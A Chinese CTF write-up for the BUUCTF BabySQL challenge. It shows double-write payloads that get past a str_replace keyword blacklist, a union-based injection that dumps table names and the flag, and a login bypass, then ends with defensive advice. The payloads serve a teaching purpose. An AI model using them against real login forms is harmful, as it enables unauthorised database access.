---
title: "【web】 buuctf-BABYSQL"
date: 2026-12-18 11:19:00
tags:
  - CTF
  - SQL注入
  - 黑名单过滤
categories: buuctf-CTF-web
---
```
# [极客大挑战 2019]BabySQL Writeup
> 题目来源：BUU CTF / Wetolink 复现环境
> 考点：字符型SQL注入、str_replace关键词过滤、双写绕过
> 环境说明：注入点在`password`参数，`username`参数部分复现环境存在异常，优先使用password注入。

## 题目描述
登录页面，需要输入用户名和密码登录。页面提示做了严格过滤，常规SQL注入关键词被拦截，需要寻找绕过方式拿到flag。

## 原理知识点
### 1、后端过滤逻辑
后端PHP核心过滤伪代码：
```php
// 单层一次性字符串替换，将黑名单关键词直接替换为空字符串
$blacklist = ['union','select','from','where','or','and'];
foreach ($blacklist as $word){
    $input = str_replace($word,"",$input);
}
```

> 
> ⚠️重要：只是普通字符串子串删除，**不是正则整词匹配，不会循环递归过滤**，因此可以使用**双写绕过**。

### 2、双写绕过原理

> 
> 核心思想：**把被过滤的关键词埋在字符串中间，当中间这一份关键词被`str_replace`删除后，剩余左右两部分拼接，还原出原始的恶意关键词**。

表格

| 原始关键词 | 双写 payload | 构造逻辑 | 替换后结果 |
| --- | --- | --- | --- |
| `or` | `oorr` | `o` + `or` + `r` | 删除中间`or`，拼接得到`or` |
| `select` | `seselectlect` | `se` + `select` + `lect` | 删除中间`select`，拼接得到`select` |
| `union` | `ununionion` | `un` + `union` + `ion` | 删除中间`union`，拼接得到`union` |
| `from` | `frfromom` | `fr` + `from` + `om` | 删除中间`from`，拼接得到`from` |
| `where` | `whwhereere` | `wh` + `where` + `ere` | 删除中间`where`，拼接得到`where` |

> 
> 注意：如果后端是**循环多次替换**、正则`\b`匹配完整单词，双写绕过直接失效。

### 3、SQL 原始语句

```
select * from user where username='$username' and password='$password'
```

注入点在`password`，属于**单引号闭合字符型注入**。

## 实操解题步骤

> 
> 建议使用 Burp Suite 抓包 POST 提交 payload，浏览器地址栏 URL 编码容易出错。
> username 随便填写，所有注入语句全部放在`password`参数。

### 步骤 1：确认注入点

传入单引号，触发 SQL 报错，证明 password 存在注入漏洞

- POST 参数：`username=admin&password=1'`

### 步骤 2：order by 判断查询列数

`order`、`by`同样会被过滤，需要双写：`oorrder bbyy`

```
username=admin&password=1' oorrder bbyy 3 %23
```

访问正常；修改为`4`页面报错，说明查询结果一共 **3 列**。

### 步骤 3：确认回显位置

使用`-1`让前面的 SQL 查询结果为空，执行 union 联合查询，观察页面回显。

```
username=admin&password=-1' ununionion seselectlect 1,2,3 %23
```

页面输出：`Hello 2`、`Your password is 3`

> 
> 回显点：第 2 列、第 3 列，可以用来输出数据库数据。

### 步骤 4：爆出当前数据库名

```
username=admin&password=-1' ununionion seselectlect 1,2,database() frfromom infoorrmation_schema.tables whwhereere table_schema=database() %23
```

得到数据库名：`geek`

### 步骤 5：查询库内全部表名

```
username=admin&password=-1' ununionion seselectlect 1,2,group_concat(table_name) frfromom infoorrmation_schema.tables whwhereere table_schema='geek' %23
```

得到表名：`b4bsql`，flag 存储在这张表。

### 步骤 6：查询表的字段名

```
username=admin&password=-1' ununionion seselectlect 1,2,group_concat(column_name) frfromom infoorrmation_schema.columns whwhereere table_name='b4bsql' %23
```

得到字段：`id,username,passwoorrd`

> 
> `password`属于黑名单关键词，查询字段名时也要双写`passwoorrd`。

### 步骤 7：获取 flag

```
username=admin&password=-1' ununionion seselectlect 1,2,group_concat(id,username,passwoorrd) frfromom geek.b4bsql %23
```

页面回显`passwoorrd`字段内容，拿到 flag。

## 补充知识点

### 万能密码登录（仅登录，拿不到 flag）

双写`oorr`构造永真条件，实现绕过登录：

```
username=admin&password=1' oorr 1=1 %23
```

> 
> 仅可以完成登录，页面不会直接返回 flag，必须使用 union 联合注入查询数据表。
> MySQL 也可以使用`||`逻辑或，不受 or 过滤影响：`password=1' || 1=1 %23`

### 常见踩坑总结

1. `#`注释符号在 URL 中会被截断，**URL 编码为`%23`**；Burp POST raw 数据包直接写`#`即可。
2. 如果空格被过滤，可以使用`/**/`替换所有空格。
3. 部分复现环境库名不是`geek`，以 payload 回显结果为准。
4. `username`参数部分靶场存在异常，优先使用`password`注入。
5. 双写绕过只适用于单层`str_replace`简单删除，遇到循环过滤 / 正则整词匹配，该绕过失效。

## 拓展思考：防御方案

1. 使用预编译语句（PDO 预处理），彻底杜绝 SQL 注入，不要依赖黑名单过滤。
2. 黑名单过滤不要使用简单`str_replace`子串删除；尽量使用正则完整单词匹配。
3. 输入做白名单校验，严格限制输入数据格式。